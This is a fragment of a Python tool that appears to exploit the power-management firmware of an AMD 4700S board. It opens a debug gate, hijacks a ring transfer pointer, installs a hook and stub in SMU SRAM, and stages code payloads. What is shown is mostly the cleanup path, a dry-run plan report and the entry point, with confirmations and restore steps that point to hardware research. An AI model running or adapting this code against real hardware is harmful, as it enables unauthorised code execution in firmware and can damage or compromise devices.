            report["steps"].append("left_unlocked")
        else:
            if not namespace.keep_runtime_installed:
                unlocker.restore_installed_regions()
                report["steps"].append("runtime_regions_restored")
            if not namespace.do_not_restore_transfer_pointer:
                unlocker.restore_transfer_pointer()
                report["steps"].append("transfer_pointer_restored")
            if not namespace.do_not_restore_ring_state:
                unlocker.restore_ring_state()
                report["steps"].append("ring_state_restored")
            if not namespace.do_not_restore_debug_gate:
                unlocker.restore_debug_gate()
                report["steps"].append("debug_gate_restored")
            report["post_cleanup_observed"] = unlocker.snapshot_live_state()
    except Exception:
        if (
            unlocker is not None
            and virtual is not None
            and unlocker.saved.get("chosen_dead_zone") is not None
            and not namespace.leave_unlocked
        ):
            try:
                if unlocker.saved.get("gate_opened"):
                    if "stub_before" in unlocker.saved:
                        unlocker.restore_installed_regions()
                    unlocker.restore_transfer_pointer()
                    if "ring_state_before" in unlocker.saved:
                        unlocker.restore_ring_state()
                    unlocker.restore_debug_gate()
                elif "transfer_pointer" in unlocker.saved:
                    # Before the gate opens, only the secure path can restore;
                    # do not invent another write mechanism. Record this state.
                    report["partial_cleanup_reason"] = "gate did not open"
            except Exception as cleanup_error:
                report["cleanup_error"] = repr(cleanup_error)
        raise
    finally:
        if virtual is not None:
            release_page(virtual)
        executor.close()
    return report


def run_dry(namespace: argparse.Namespace) -> dict[str, Any]:
    planned_reads = dead_zone_reads(DEBUG_GATE, namespace.lower_bound)
    example_stream = stream_pointer_takeover(0x7ACC)
    return {
        "mode": "dry_run",
        "flash_used": False,
        "execute_permitted": False,
        "profile": {
            "target": "AMD 4700S C03 PMFW 0.46.D.0",
            "ring_base": f"{RING_BASE:#x}",
            "ring_index": RING_INDEX,
            "transfer_pointer": f"{TRANSFER_POINTER:#x}",
            "debug_gate": f"{DEBUG_GATE:#x}",
            "new_entry": f"{NEW_ENTRY_ADDRESS:#x}",
            "hook": f"{HOOK_ADDRESS:#x}:{HOOK_ORIGINAL.hex()}->{HOOK_PATH.name}",
            "stub": f"{PAYLOAD_FUNCTION - 0x100:#x}",
            "scratch": f"{SCRATCH_BLOCK:#x}",
            "payload": (
                f"{PAYLOAD_FUNCTION:#x}:unstaged"
                if namespace.payload_kind == "none"
                else f"{PAYLOAD_FUNCTION:#x}:{MAGIC_RETURN_PATH.name if namespace.payload_kind == 'magic_return' else LOOPBACK_PROBE_PATH.name if namespace.payload_kind == 'loopback' else WAKE_PAYLOAD_PATH.name}"
            ),
            "payload_kind": namespace.payload_kind,
        },
        "lower_bound": {
            "value": f"{namespace.lower_bound:#x}",
            "classification": (
                "native C03 decoded-text boundary; runtime reuse of static-zero bytes remains unproven"
            ),
            "highest_possible_dead_zone": f"{DEBUG_GATE - 0x20:#x}",
            "solver": "upstream cumulative-buffer scan over contiguous 72-byte reads",
        },
        "dead_zone_reads": [f"{address:#x}" for address in planned_reads],
        "ring_pointer_takeover": [[f"{value:#x}" if isinstance(value, int) else value for value in entry] for entry in example_stream],
        "confirmation_required": CONFIRMATION,
        "restore_contract": {
            "ring_region": [f"{RING_BASE:#x}", f"{RING_REGION_LENGTH:#x}"],
            "default_steps": [
                "runtime_regions_restored",
                "transfer_pointer_restored",
                "ring_state_restored",
                "debug_gate_restored",
            ],
            "note": "Restores exact pre-change bytes captured after dead-zone discovery.",
        },
        "preconfig_allow_list": {
            "first": f"{C03_PRECONFIG_FIRST:#x}",
            "second": f"{C03_PRECONFIG_SECOND:#x}",
            "third": f"{C03_PRECONFIG_THIRD:#x}",
            "basis": "normalized mnemonic/call-stream match to BC P5 0x24594/0x24878; C03 prep parent calls both",
            "third_basis": (
                "C03 0x22f14 is the exact normalized analogue of BC P5 0x23a64; "
                "selector 25 maps to row 7 and parameter word 0xf60c in both table layouts, "
                "but C03's clock operand source remains unresolved"
            ),
            "third_usage": "opt-in only; requires --third-value and follows both stock helpers",
            "warning": "these are native power/configuration calls and require explicit authorization",
        },
        "not_implemented": [
            "proof that C03 runtime accepts the exact ring sequence",
            "serial exclusion of concurrent Q2 producers during ring restore",
            "runtime proof that P, hook, stub and payload pages are writable/executable",
            "a validated response to timeout or hardware fault",
        ],
        "payload_modes": {
            "none": "default; never writes code",
            "loopback": "returns host-provided magic through RPC; safest first-stage injection",
            "magic_return": "six-byte ld/echo/ret proving SRAM executes; write lands in scratch, not MMIO",
            "preconfig": "installs stub/hook only and can invoke the two C03-native preparation helpers",
            "wake": "265-byte conditional state-transition candidate; unvalidated register writes",
        },
        "host_credit_loop": {
            "trigger": "--host-credit-loop (requires gate open)",
            "transactions_per_target": 4,
            "targets": CREDIT_LOOP_TARGETS,
            "selector_fabric": f"{CREDIT_SELECTOR_ADDRESS:#x}",
            "credit_fabric_addresses": [f"{address:#x}" for address, *_ in CREDIT_TARGETS],
            "mapping_basis": (
                "0x08000000 local→fabric delta proven for 0x0100b000→0x0900b000; "
                "0x0113xxxx→0x0913xxxx extrapolation intentionally flagged"
            ),
            "verification": "every write followed by independent read-back; mismatch aborts",
            "rollback": "not implemented; records all before/wrote/readback triples",
        },
        "hashes": {
            "hook": sha256(HOOK_PATH),
            "stub": sha256(STUB_PATH),
            "wake_payload": sha256(WAKE_PAYLOAD_PATH),
            "loopback_probe": sha256(LOOPBACK_PROBE_PATH),
            "magic_return": sha256(MAGIC_RETURN_PATH),
        },
        "remaining_live_unknowns": [
            "whether the Q2 ring takeover is accepted by C03 at runtime",
            "whether 0x12000 is writable SMU SRAM",
            "whether 0x12100 is executable SMU SRAM",
            "whether C03's third-helper safe operand can be chosen without measurement",
        ],
        "unproven_by_tests": {
            "runtime_SRAM_permissions": "static zero-fill is placement evidence only",
            "third_helper_operand": "source value exists in P5 clock field; C03 equivalent unresolved",
        },
    }


def main() -> int:
    namespace = build_parser().parse_args()
    try:
        report = run_execute(namespace) if namespace.execute else run_dry(namespace)
    except (GuardedRunnerError, OSError, ValueError, SmuError) as error:
        print(f"error: {error}", file=sys.stderr)
        return 1
    print(json.dumps(report, indent=2, sort_keys=True))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
